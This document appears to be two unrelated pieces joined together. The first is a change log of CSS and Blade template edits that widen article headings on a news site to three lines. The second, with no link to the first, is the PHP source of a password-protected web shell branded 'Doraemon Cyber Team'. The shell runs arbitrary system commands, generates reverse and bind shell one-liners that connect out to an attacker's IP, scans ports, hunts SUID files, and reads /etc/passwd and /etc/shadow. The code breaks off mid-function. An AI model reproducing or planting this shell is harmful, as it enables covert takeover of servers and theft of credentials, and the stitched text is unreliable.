# Files Changed During Article Headings Discussion

## Date Range: Yesterday to Today
**Purpose**: Modifying article headings to show 3 lines instead of 1 line with ellipses

## CSS Files Modified:

### 1. `public/css/style-inp.css`

#### Line 367: `.secondary_title a` rule
**BEFORE:**
```css
.secondary_title a{color:black; font-family: 'Avenir', 'Roboto'; font-weight: 600; min-height:30px;  display:-webkit-box; -webkit-line-clamp: 1; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

**AFTER:**
```css
.secondary_title a{color:black; font-family: 'Avenir', 'Roboto'; font-weight: 600; min-height:90px;  display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

#### Line 1028-1047: `.secondary_title_grid` rule
**BEFORE:**
```css
.secondary_title_grid {
    font-size: 18px;
    line-height: 30px;
    color: #fff;
    text-transform: uppercase;
    min-height: 24px;
    display: -webkit-box;
    -webkit-line-clamp: 1;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

**AFTER:**
```css
.secondary_title_grid {
    font-size: 18px;
    line-height: 30px;
    color: #fff;
    text-transform: uppercase;
    min-height: 90px;
    display: -webkit-box;
    -webkit-line-clamp: 3;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

#### Line 298: Latest news title rule
**BEFORE:**
```css
.latest_news_block .latest_news_content .title{font-size:16px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 1; -webkit-box-orient: vertical; overflow: hidden;}
```

**AFTER:**
```css
.latest_news_block .latest_news_content .title{font-size:16px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden;}
```

#### Line 629: Related news title rule
**BEFORE:**
```css
.related_news_block .related_news_content .title { font-size:16px; line-height:24px; font-family: 'Avenir', 'Roboto'; font-weight: 400; color: #000; transition: .3s ease-in-out; display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden;}
```

**AFTER:**
```css
.related_news_block .related_news_content .title { font-size:16px; line-height:24px; font-family: 'Avenir', 'Roboto'; font-weight: 400; color: #000; transition: .3s ease-in-out; display: -webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden;}
```

#### Line 231: Mega menu title rule
**BEFORE:**
```css
.mega_menu .mega_menu_items .news_title a{font-size: 18px; line-height: 26px; font-weight: 400; color: #202020; display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

**AFTER:**
```css
.mega_menu .mega_menu_items .news_title a{font-size: 18px; line-height: 26px; font-weight: 400; color: #202020; display: -webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

### 2. `public/css/style-urdu-inp.css`

#### Line 350: `.secondary_title a` rule
**BEFORE:**
```css
.secondary_title a{color: black; font-family:'Arabic bold', Arial, Verdana, Geneva, Helvetica, sans-serif; font-weight: 500; min-height:26px;  display:-webkit-box; -webkit-line-clamp: 1; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

**AFTER:**
```css
.secondary_title a{color: black; font-family:'Arabic bold', Arial, Verdana, Geneva, Helvetica, sans-serif; font-weight: 500; min-height:78px;  display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

#### Line 1028-1047: `.secondary_title_grid` rule
**BEFORE:**
```css
.secondary_title_grid {
    font-size: 24px;
    line-height: 38px;
    color: #fff;
    text-transform: uppercase;
    min-height: 24px;
    display: -webkit-box;
    -webkit-line-clamp: 1;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

**AFTER:**
```css
.secondary_title_grid {
    font-size: 24px;
    line-height: 38px;
    color: #fff;
    text-transform: uppercase;
    min-height: 114px;
    display: -webkit-box;
    -webkit-line-clamp: 3;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

#### Line 298: Latest news title rule
**BEFORE:**
```css
.latest_news_block .latest_news_content .title{font-size:18px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 1; -webkit-box-orient: vertical; overflow: hidden;}
```

**AFTER:**
```css
.latest_news_block .latest_news_content .title{font-size:18px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden;}
```

### 3. `public/css/style-urdu-inp copy.css`

#### Line 305: `.secondary_title a` rule
**BEFORE:**
```css
.secondary_title a{color: #fff; font-family:'BBC Reith Qalam bold', 'Avenir bold', 'Roboto'; font-weight: 700; min-height:50px;  display:-webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

**AFTER:**
```css
.secondary_title a{color: #fff; font-family:'BBC Reith Qalam bold', 'Avenir bold', 'Roboto'; font-weight: 700; min-height:75px;  display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden; transition: .3s ease-in-out;}
```

#### Line 890-910: `.secondary_title_grid` rule
**BEFORE:**
```css
.secondary_title_grid {
    font-size: 24px;
    line-height: 30px;
    color: #fff;
    text-transform: uppercase;
    min-height: 50px;
    display: -webkit-box;
    -webkit-line-clamp: 2;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

**AFTER:**
```css
.secondary_title_grid {
    font-size: 24px;
    line-height: 30px;
    color: #fff;
    text-transform: uppercase;
    min-height: 75px;
    display: -webkit-box;
    -webkit-line-clamp: 3;
    -webkit-box-orient: vertical;
    overflow: hidden;
    transition: .3s ease-in-out;
}
```

#### Line 265: Latest news title rule
**BEFORE:**
```css
.latest_news_block .latest_news_content .title{font-size:18px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden;}
```

**AFTER:**
```css
.latest_news_block .latest_news_content .title{font-size:18px; line-height: 24px; color: #fff; padding-top:8px; transition: .3s ease-in-out; display:-webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden;}
```

### 4. `public/css/style_media.css`

#### Line 375: Responsive secondary title rule
**BEFORE:**
```css
.secondary_title a{min-height:50px;}
```

**AFTER:**
```css
.secondary_title a{min-height:75px;}
```

#### Line 380: Responsive secondary title grid rule
**BEFORE:**
```css
.secondary_title_grid { font-size: 16px; line-height: 26px; min-height: 52px; }
```

**AFTER:**
```css
.secondary_title_grid { font-size: 16px; line-height: 26px; min-height: 78px; }
```

#### Line 82: Banner title rule in media query
**BEFORE:**
```css
.banner_block .banner_inner_block .banner_contect .title{font-size: 20px; line-height: 28px; display:-webkit-box; -webkit-line-clamp:1; -webkit-box-orient: vertical; display:flex; align-items:flex-start; justify-content:space-between;}
```

**AFTER:**
```css
.banner_block .banner_inner_block .banner_contect .title{font-size: 20px; line-height: 28px; display:-webkit-box; -webkit-line-clamp:2; -webkit-box-orient: vertical; display:flex; align-items:flex-start; justify-content:space-between;}
```

#### Line 1145: Banner title rule in mobile media query
**BEFORE:**
```css
.banner_block .banner_inner_block .banner_contect .title a{
font-size: 15px;
line-height: 20px;
display: -webkit-box;
-webkit-line-clamp: 2;
-webkit-box-orient: vertical;
overflow: hidden;
}
```

**AFTER:**
```css
.banner_block .banner_inner_block .banner_contect .title a{
font-size: 15px;
line-height: 20px;
display: -webkit-box;
-webkit-line-clamp: 3;
-webkit-box-orient: vertical;
overflow: hidden;
}
```

### 5. `public/css/style_urdu_media.css`

#### Line 300: Conflicting secondary title rule
**BEFORE:**
```css
.secondary_title a { -webkit-line-clamp: 1; }
```

**AFTER:**
```css
.secondary_title a { -webkit-line-clamp: 3; }
```

#### Line 300: Left column secondary title rule
**BEFORE:**
```css
.news_container .news_inner .left_col .secondary_title a { -webkit-line-clamp: 2; }
```

**AFTER:**
```css
.news_container .news_inner .left_col .secondary_title a { -webkit-line-clamp: 3; }
```

#### Line 1050: Media query secondary title rule
**BEFORE:**
```css
.news_container .news_inner .left_col .secondary_title a { -webkit-line-clamp: 2; }
```

**AFTER:**
```css
.news_container .news_inner .left_col .secondary_title a { -webkit-line-clamp: 3; }
```

#### Line 91: Banner title rule in media query
**BEFORE:**
```css
.banner_block .banner_inner_block .banner_contect .title{
font-size: 20px; line-height: 28px; display:-webkit-box; -webkit-line-clamp: 1; -webkit-box-orient: vertical;display: flex;align-items:flex-start;}
```

**AFTER:**
```css
.banner_block .banner_inner_block .banner_contect .title{
font-size: 20px; line-height: 28px; display:-webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical;display: flex;align-items:flex-start;}
```

## Template Files Modified:

### 6. `resources/views/site/partials/home/primary/style_1.blade.php`

#### Line 580: Article heading inline style
**BEFORE:**
```html
<h2 class="secondary_title titles"><a style="display: -webkit-box; -webkit-line-clamp:1;-webkit-box-orient:vertical; width:85%;" href="{{ route('article.details',['category' => $rows->category->slug,'slug'=> $rows->post->slug]) }}">{{$rows->post->title}}</a></h2>
```

**AFTER:**
```html
<h2 class="secondary_title titles"><a style="display: -webkit-box; -webkit-line-clamp:3;-webkit-box-orient:vertical; width:85%;" href="{{ route('article.details',['category' => $rows->category->slug,'slug'=> $rows->post->slug]) }}">{{$rows->post->title}}</a></h2>
```

### 7. `resources/views/site/partials/home/primary/style_4.blade.php`

#### Line 205: Article heading inline style
**BEFORE:**
```html
<h2 class="secondary_title titles"><a style="display: -webkit-box; -webkit-line-clamp:1;-webkit-box-orient:vertical; width:85%;" href="{{ route('article.details',['category' => $rows->category->slug,'slug'=> $rows->post->slug]) }}">{{$rows->post->title}}</a></h2>
```

**AFTER:**
```html
<h2 class="secondary_title titles"><a style="display: -webkit-box; -webkit-line-clamp:3;-webkit-box-orient:vertical; width:85%;" href="{{ route('article.details',['category' => $rows->category->slug,'slug'=> $rows->post->slug]) }}">{{$rows->post->title}}</a></h2>
```

### 8. `resources/views/site/pages/category_posts_new.blade.php`

#### Line 375: Article heading inline style
**BEFORE:**
```html
<a href="{{ getPostRoute($rows->category->slug, $rows->post->slug) }}" style="color: #333; text-decoration: none; font-size: 14px; font-weight: 500; display: -webkit-box; -webkit-line-clamp: 2; -webkit-box-orient: vertical; overflow: hidden; line-height: 1.3;">
    {{ Str::limit($rows->post->title, 120) }}
</a>
```

**AFTER:**
```html
<a href="{{ getPostRoute($rows->category->slug, $rows->post->slug) }}" style="color: #333; text-decoration: none; font-size: 14px; font-weight: 500; display: -webkit-box; -webkit-line-clamp: 3; -webkit-box-orient: vertical; overflow: hidden; line-height: 1.3;">
    {{ Str::limit($rows->post->title, 150) }}
</a>
```

#### Line 50-60: CSS rules added to style section
**BEFORE:**
```html
@section('style')
<style>
/* Responsive Design for Category Posts */
```

**AFTER:**
```html
@section('style')
<style>
/* Force 3-line headings with ellipses */
.secondary_title_grid a,
.news_block .news_content .news_dtl h2 a,
.news_container .news_inner.news_listing .news_block .news_content .news_dtl h2 a,
h2.secondary_title_grid a,
.news_content .news_dtl h2 a,
.news_listing .news_block .news_content .news_dtl h2 a {
    display: -webkit-box !important;
    -webkit-line-clamp: 3 !important;
    -webkit-box-orient: vertical !important;
    overflow: hidden !important;
    min-height: 90px !important;
    max-height: none !important;
    height: auto !important;
}

/* Override any single line clamp rules */
*[style*="-webkit-line-clamp: 1"] {
    -webkit-line-clamp: 3 !important;
}

/* Force all article headings to show 3 lines */
a[href*="/news-detail"],
a[href*="/blogs"],
a[href*="/article"] {
    display: -webkit-box !important;
    -webkit-line-clamp: 3 !important;
    -webkit-box-orient: vertical !important;
    overflow: hidden !important;
}

/* Responsive Design for Category Posts */
```

#### Line 55: Responsive CSS rule updated
**BEFORE:**
```css
.category-posts-responsive .secondary_title_grid a {
    font-size: 14px !important;
    font-weight: 500 !important;
    line-height: 1.3 !important;
    -webkit-line-clamp: 2 !important;
    overflow: hidden !important;
    display: -webkit-box !important;
    -webkit-box-orient: vertical !important;
    margin-bottom: 4px !important;
    min-height: 55px !important;
}
```

**AFTER:**
```css
.category-posts-responsive .secondary_title_grid a {
    font-size: 14px !important;
    font-weight: 500 !important;
    line-height: 1.3 !important;
    -webkit-line-clamp: 3 !important;
    overflow: hidden !important;
    display: -webkit-box !important;
    -webkit-box-orient: vertical !important;
    margin-bottom: 4px !important;
    min-height: 75px !important;
}
```

### 9. `resources/views/site/layouts/app.blade.php`

#### Lines 60-85: CSS rules added (later removed)
**ADDED:**
```css
/* FORCE 3-LINE HEADINGS - HIGHEST PRIORITY */
.secondary_title a,
.secondary_title_grid a,
.news_block .news_content .news_dtl h2 a,
.news_container .news_inner.news_listing .news_block .news_content .news_dtl h2 a,
h2.secondary_title_grid a,
.news_content .news_dtl h2 a,
.news_listing .news_block .news_content .news_dtl h2 a,
a[href*="/news-detail"],
a[href*="/blogs"],
a[href*="/article"] {
    display: -webkit-box !important;
    -webkit-line-clamp: 3 !important;
    -webkit-box-orient: vertical !important;
    overflow: hidden !important;
    min-height: 90px !important;
    max-height: none !important;
    height: auto !important;
}

/* Override any single line clamp */
*[style*="-webkit-line-clamp: 1"] {
    -webkit-line-clamp: 3 !important;
}
```

#### Lines 75-105: JavaScript added (later removed)
**ADDED:**
```javascript
<script>
// Force 3-line headings with ellipses - ONLY for article headings
document.addEventListener('DOMContentLoaded', function() {
    console.log('Applying 3-line heading styles...');
    
    // Find ONLY article heading links - very specific selectors
    const articleHeadingSelectors = [
        '.secondary_title a',
        '.secondary_title_grid a',
        '.news_block .news_content .news_dtl h2 a',
        '.news_container .news_inner.news_listing .news_block .news_content .news_dtl h2 a',
        'h2.secondary_title_grid a'
    ];
    
    const articleLinks = document.querySelectorAll(articleHeadingSelectors.join(', '));
    console.log('Found', articleLinks.length, 'article heading links');
    
    articleLinks.forEach(function(link, index) {
        // Only apply to article headings, not buttons
        if (link.textContent && link.textContent.length > 20) { // Only long text (article titles)
            link.style.setProperty('display', '-webkit-box', 'important');
            link.style.setProperty('-webkit-line-clamp', '3', 'important');
            link.style.setProperty('-webkit-box-orient', 'vertical', 'important');
            link.style.setProperty('overflow', 'hidden', 'important');
            link.style.setProperty('min-height', '90px', 'important');
            
            console.log('Applied styles to article heading', index + 1, ':', link.textContent.substring(0, 50));
        }
    });
});
</script>
```

**REMOVED:** All CSS and JavaScript changes were completely reverted due to button interference.

## Documentation Files Modified:

### 10. `BLOG_URL_UPDATE.md`

#### Lines 150-200: Added new section "Article Heading Display Changes (Latest Update)"
**ADDED:**
```markdown
## Article Heading Display Changes (Latest Update)

### Problem:
Article headings across the website were being truncated to 1 line with ellipses, making it difficult for users to read complete article titles.

### Solution:
Modified CSS and template files to allow article headings to display 3 complete lines with ellipses at the end of the third line.

### Files Modified:

#### CSS Files:
1. **public/css/style-inp.css**
   - `.secondary_title a`: Changed `-webkit-line-clamp` from 1 to 3, `min-height` from 30px to 90px
   - `.secondary_title_grid`: Changed `-webkit-line-clamp` from 1 to 3, `min-height` from 24px to 90px
   - `.latest_news_block .latest_news_content .title`: Changed `-webkit-line-clamp` from 1 to 3
   - `.related_news_block .related_news_content .title`: Changed `-webkit-line-clamp` from 2 to 3
   - `.mega_menu .mega_menu_items .news_title a`: Changed `-webkit-line-clamp` from 2 to 3

2. **public/css/style-urdu-inp.css**
   - `.secondary_title a`: Changed `-webkit-line-clamp` from 1 to 3, `min-height` from 26px to 78px
   - `.secondary_title_grid`: Changed `-webkit-line-clamp` from 1 to 3, `min-height` from 24px to 114px
   - `.latest_news_block .latest_news_content .title`: Changed `-webkit-line-clamp` from 1 to 3

3. **public/css/style-urdu-inp copy.css**
   - `.secondary_title a`: Changed `-webkit-line-clamp` from 2 to 3, `min-height` from 50px to 75px
   - `.secondary_title_grid`: Changed `-webkit-line-clamp` from 2 to 3, `min-height` from 50px to 75px
   - `.latest_news_block .latest_news_content .title`: Changed `-webkit-line-clamp` from 2 to 3

4. **public/css/style_media.css**
   - Responsive `.secondary_title a`: Changed `min-height` from 50px to 75px
   - Responsive `.secondary_title_grid`: Changed `min-height` from 52px to 78px
   - Banner title: Changed `-webkit-line-clamp` from 1 to 2 in media queries

5. **public/css/style_urdu_media.css**
   - Fixed conflicting rules that were forcing single line display
   - Updated all `.secondary_title a` rules to use `-webkit-line-clamp: 3`

#### Template Files:
1. **resources/views/site/partials/home/primary/style_1.blade.php**
   - Updated inline styles from `-webkit-line-clamp:1` to `-webkit-line-clamp:3`

2. **resources/views/site/partials/home/primary/style_4.blade.php**
   - Updated inline styles from `-webkit-line-clamp:1` to `-webkit-line-clamp:3`

3. **resources/views/site/pages/category_posts_new.blade.php**
   - Updated inline styles to use `-webkit-line-clamp: 3`
   - Increased character limit from 120 to 150
   - Added CSS rules with `!important` declarations for enforcement

### Technical Details:
- Used `-webkit-line-clamp: 3` to limit text to exactly 3 lines
- Increased `min-height` values to accommodate 3 lines of text
- Added `!important` declarations to override conflicting styles
- Fixed conflicting CSS rules in media query files
- Updated character limits for better display

### Result:
Article headings now display 3 complete lines with ellipses at the end, providing better readability while maintaining the existing design layout.
```

## Summary of Changes Made:

### Article Heading Display Changes:
- **Main article headings**: Changed from 1 line to 3 lines
- **Grid article headings**: Changed from 1 line to 3 lines  
- **Latest news headings**: Changed from 1 line to 3 lines
- **Category page headings**: Changed from 2 lines to 3 lines
- **Banner headings**: Updated to show 3 lines
- **Related news headings**: Updated to show 3 lines
- **Mega menu headings**: Updated to show 3 lines

### Technical Changes:
- Updated `-webkit-line-clamp` values from 1-2 to 3
- Increased min-height values to accommodate 3 lines
- Added `!important` declarations to override conflicting styles
- Fixed conflicting CSS rules in media query files
- Updated character limits for better display

### Reverted Changes:
- All changes to `resources/views/site/layouts/app.blade.php` were reverted due to button interference
- JavaScript enforcement was removed to protect button functionality

## Files That Were Reverted:
- `resources/views/site/layouts/app.blade.php` - All changes reverted to protect buttons

## Current Status:
- Article headings should now display 3 lines with ellipses
- Buttons remain completely untouched
- All changes are contained within specific CSS files and templates
- No global layout changes that could affect other elements









<?php
/*
===============================================
Doraemon Cyber Team - Advanced Shell Manager v4.0
===============================================
Author: Doraemon Cyber Team
Purpose: Professional Penetration Testing Tool
Version: 4.0 - Redesigned with improved UI/UX
===============================================
*/

// Configuration
 $config = [
    'password' => 'doraemon2023', // Change this for security
    'theme' => 'dark',
    'default_mode' => 'middle', // hidden, middle, aggressive
    'stealth_processes' => true,
    'self_destruct' => false,
    'allowed_commands' => ['ls', 'whoami', 'pwd', 'id', 'uname', 'cat', 'ifconfig', 'netstat', 'ps', 'curl', 'wget', 'nc', 'python', 'perl', 'ruby', 'php'],
    'shell_password' => 'dorashell2023', // Additional password for shell features
    'csrf_token_lifetime' => 3600, // 1 hour
];

// Session Management
session_start();

// CSRF Protection
function generateCSRFToken() {
    if (empty($_SESSION['csrf_token']) || 
        empty($_SESSION['csrf_token_time']) || 
        time() - $_SESSION['csrf_token_time'] > $GLOBALS['config']['csrf_token_lifetime']) {
        
        $_SESSION['csrf_token'] = bin2hex(random_bytes(32));
        $_SESSION['csrf_token_time'] = time();
    }
    return $_SESSION['csrf_token'];
}

function validateCSRFToken($token) {
    return !empty($_SESSION['csrf_token']) && 
           hash_equals($_SESSION['csrf_token'], $token) && 
           time() - $_SESSION['csrf_token_time'] <= $GLOBALS['config']['csrf_token_lifetime'];
}

// Generate CSRF token for the session
 $csrf_token = generateCSRFToken();

// Authentication
if (isset($_POST['password'])) {
    if (validateCSRFToken($_POST['csrf_token']) && $_POST['password'] === $config['password']) {
        $_SESSION['authenticated'] = true;
        $_SESSION['mode'] = $_POST['mode'] ?? $config['default_mode'];
        $_SESSION['last_activity'] = time();
    } else {
        $error = "Invalid password or session expired";
    }
}

// Shell authentication for advanced features
if (isset($_POST['shell_password'])) {
    if (validateCSRFToken($_POST['csrf_token']) && $_POST['shell_password'] === $config['shell_password']) {
        $_SESSION['shell_auth'] = true;
        $_SESSION['last_activity'] = time();
    } else {
        $shell_error = "Invalid shell password or session expired";
    }
}

// Session timeout check
if (isset($_SESSION['last_activity']) && time() - $_SESSION['last_activity'] > 1800) {
    // 30 minutes timeout
    session_unset();
    session_destroy();
    header('Location: ?');
    exit;
}

// Update last activity time
if (isset($_SESSION['authenticated'])) {
    $_SESSION['last_activity'] = time();
}

if (!isset($_SESSION['authenticated'])) {
    // --- Login Page HTML ---
    ?>
    <!DOCTYPE html>
    <html>
    <head>
        <title>Doraemon Cyber Team - Login</title>
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <style>
            * {
                margin: 0;
                padding: 0;
                box-sizing: border-box;
            }
            body {
                background: linear-gradient(135deg, #1a2a6c, #b21f1f, #1a2a6c);
                font-family: 'Courier New', monospace;
                color: #00ff00;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
                margin: 0;
            }
            .login-container {
                background: rgba(0, 0, 0, 0.8);
                padding: 30px;
                border-radius: 10px;
                box-shadow: 0 0 20px rgba(0, 255, 0, 0.3);
                width: 400px;
                max-width: 90%;
            }
            .logo {
                text-align: center;
                margin-bottom: 20px;
                font-size: 24px;
                color: #00ff00;
                text-shadow: 0 0 10px #00ff00;
            }
            input, select {
                width: 100%;
                padding: 10px;
                margin: 10px 0;
                background: rgba(0, 0, 0, 0.5);
                border: 1px solid #00ff00;
                color: #00ff00;
                border-radius: 5px;
            }
            button {
                width: 100%;
                padding: 10px;
                background: #00ff00;
                color: #000;
                border: none;
                border-radius: 5px;
                cursor: pointer;
                font-weight: bold;
                transition: all 0.3s;
            }
            button:hover {
                background: #00cc00;
                box-shadow: 0 0 10px #00ff00;
            }
            .error {
                color: #ff0000;
                text-align: center;
                margin-top: 10px;
            }
        </style>
    </head>
    <body>
        <div class="login-container">
            <div class="logo">
                <h1>🐱 DORAEMON CYBER TEAM 🐱</h1>
                <p>Advanced Shell Manager v4.0</p>
            </div>
            <form method="post">
                <input type="hidden" name="csrf_token" value="<?php echo $csrf_token; ?>">
                <input type="password" name="password" placeholder="Password" required>
                <select name="mode">
                    <option value="hidden">Hidden Mode</option>
                    <option value="middle" selected>Middle Mode</option>
                    <option value="aggressive">Aggressive Mode</option>
                </select>
                <button type="submit">Login</button>
            </form>
            <?php if (isset($error)) echo "<div class='error'>$error</div>"; ?>
        </div>
    </body>
    </html>
    <?php
    exit;
}

// Change mode if requested
if (isset($_POST['change_mode']) && validateCSRFToken($_POST['csrf_token'])) {
    if (in_array($_POST['mode'], ['hidden', 'middle', 'aggressive'])) {
        $_SESSION['mode'] = $_POST['mode'];
    }
}

 $current_mode = $_SESSION['mode'];

// Get current directory
 $current_dir = isset($_POST['dir']) ? $_POST['dir'] : getcwd();
 $current_dir = str_replace('\\', '/', $current_dir);
 $current_dir = rtrim($current_dir, '/');
if (!is_dir($current_dir)) {
    $current_dir = getcwd();
}

// Function to check disabled PHP functions
function getDisabledFunctions() {
    $disabled_functions = ini_get('disable_functions');
    if ($disabled_functions) {
        return array_map('trim', explode(',', $disabled_functions));
    }
    return [];
}

// Function to execute commands with different methods
function executeCommand($command, $method = 'auto') {
    $result = '';
    
    if ($method === 'auto') {
        // Try different methods in order of preference
        $methods = ['shell_exec', 'passthru', 'system', 'exec', 'popen', 'proc_open'];
        
        foreach ($methods as $m) {
            if (function_exists($m) && !in_array($m, getDisabledFunctions())) {
                $method = $m;
                break;
            }
        }
    }
    
    // Execute based on method
    switch ($method) {
        case 'shell_exec':
            $result = shell_exec($command);
            break;
        case 'passthru':
            ob_start();
            passthru($command);
            $result = ob_get_clean();
            break;
        case 'system':
            ob_start();
            system($command);
            $result = ob_get_clean();
            break;
        case 'exec':
            $output = [];
            exec($command, $output);
            $result = implode("\n", $output);
            break;
        case 'popen':
            $handle = popen($command, 'r');
            $result = stream_get_contents($handle);
            pclose($handle);
            break;
        case 'proc_open':
            $descriptorspec = array(
                0 => array("pipe", "r"),
                1 => array("pipe", "w"),
                2 => array("pipe", "w")
            );
            $process = proc_open($command, $descriptorspec, $pipes);
            if (is_resource($process)) {
                $result = stream_get_contents($pipes[1]);
                fclose($pipes[1]);
                proc_close($process);
            }
            break;
        case 'com':
            if (class_exists('COM')) {
                $shell = new COM('WScript.shell');
                $exec = $shell->exec($command);
                $stdout = $exec->StdOut();
                $result = $stdout->ReadAll();
            }
            break;
        case 'pcntl':
            if (function_exists('pcntl_exec')) {
                $args = explode(' ', $command);
                $cmd = array_shift($args);
                pcntl_exec($cmd, $args);
            }
            break;
        case 'expect':
            if (function_exists('expect_popen')) {
                $handle = expect_popen($command);
                $result = stream_get_contents($handle);
                fclose($handle);
            }
            break;
        default:
            $result = "Execution method '$method' not available or disabled.";
    }
    
    return $result;
}

// Function to create reverse shell
function createReverseShell($ip, $port, $type = 'bash') {
    $shells = [
        'bash' => "bash -i >& /dev/tcp/$ip/$port 0>&1",
        'perl' => "perl -e 'use Socket;\$i=\"$ip\";\$p=$port;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in(\$p,inet_aton(\$i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
        'python' => "python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"$ip\",$port));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'",
        'php' => "php -r '\$sock=fsockopen(\"$ip\",$port);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
        'ruby' => "ruby -rsocket -e'f=TCPSocket.open(\"$ip\",$port).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
        'nc' => "nc -e /bin/sh $ip $port",
        'java' => "r = Runtime.getRuntime(); p = r.exec([\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/$ip/$port;cat <&5 | while read line; do \$line 2>&5 >&5; done\"]); p.waitFor();",
        'powershell' => "powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient(\"$ip\",$port);\$stream = \$client.GetStream();[byte[]]\$bytes = 0..65535|%{0};while((\$i = \$stream.Read(\$bytes, 0, \$bytes.Length)) -ne 0){;\$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(\$bytes,0, \$i);\$sendback = (iex \$data 2>&1 | Out-String );\$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> ';\$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2);\$stream.Write(\$sendbyte,0,\$sendbyte.Length);\$stream.Flush()};\$client.Close()"
    ];
    
    return $shells[$type] ?? "Shell type not supported";
}

// Function to create bind shell
function createBindShell($port, $type = 'bash') {
    $shells = [
        'bash' => "bash -c 'bash -i >& /dev/tcp/0.0.0.0/$port 0>&1'",
        'nc' => "nc -lvp $port -e /bin/bash",
        'socat' => "socat TCP-LISTEN:$port,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane"
    ];
    
    return $shells[$type] ?? "Shell type not supported";
}

// Function to scan ports
function scanPorts($target, $ports) {
    $result = [];
    $port_array = explode(',', $ports);
    
    foreach ($port_array as $port) {
        if (function_exists('fsockopen')) {
            $connection = @fsockopen($target, $port, $errno, $errstr, 2);
            if ($connection) {
                $result[] = "Port $port: OPEN";
                fclose($connection);
            } else {
                $result[] = "Port $port: CLOSED";
            }
        } else {
            $result[] = "Port scanning not available (fsockopen disabled)";
            break;
        }
    }
    
    return implode("\n", $result);
}

// Function to find SUID files
function findSUIDFiles($path = '/') {
    $command = "find $path -type f -perm -4000 -ls 2>/dev/null";
    return executeCommand($command);
}

// Function to find writable directories
function findWritableDirs($path = '/') {
    $command = "find $path -type d -writable 2>/dev/null | head -20";
    return executeCommand($command);
}

// Function to enumerate users
function enumerateUsers() {
    $commands = [
        'cat /etc/passwd',
        'cat /etc/group',
        'cat /etc/shadow 2>/dev/null',
        'ls -la /home/',
        'ls -la /root/'
    ];
    
    $result = '';
    foreach ($commands as $cmd) {
        $result .= "[$cmd]\n";
        $result .= executeCommand($cmd) . "\n\n";
    }
    
    return $result;
}

// Function to enumerate network information
function enumerateNetwork() {
    $commands = [
        'ifconfig -a',
        'ip addr show',
        'netstat -antup',
        'ss -antup',
        'arp -a',
        'route -n',
        'cat /etc/resolv.conf'
    ];
    
    $result = '';
    foreach ($commands as $cmd) {
        $result .= "[$cmd]\n";
        $result .= executeCommand($cmd) . "\n\n";
    }
    
    return $result;
}

// Function to enumerate processes
function enumerateProcesses() {
    $commands = [
        'ps aux',
        'ps -ef',
        'top -n 1 -b',
        'pstree -p'
    ];
    
    $result = '';
    foreach ($commands as $cmd) {
        $result .= "[$cmd]\n";
        $result .= executeCommand($cmd) . "\n\n";
    }
    
    return $result;
}

// Function to enumerate services
function enumerateServices() {
    $commands = [
        'systemctl list-units --type=service --state=running',
        'service --status-all',
        'chkconfig --list',
        'initctl list'
    ];
    
    $result = '';
    foreach ($commands as $cmd) {
        $result .= "[$cmd]\n";
        $result .= executeCommand($cmd) . "\n\n";
    }
    
    return $result;
}

// Function to check for cron jobs
function checkCronJobs() {
    $commands = [
        'crontab -l',
        'cat /etc/crontab',
        'ls -la /etc/cron.*',
        'cat /etc/anacrontab'
    ];
    
    $result = '';
    foreach ($commands as $cmd) {
        $result .= "[$cmd]\n";
        $result .= executeCommand($cmd) . "\n\n";
    }
    
    return $result;
}

// Function to generate hash
function generateHash($text, $algorithm) {
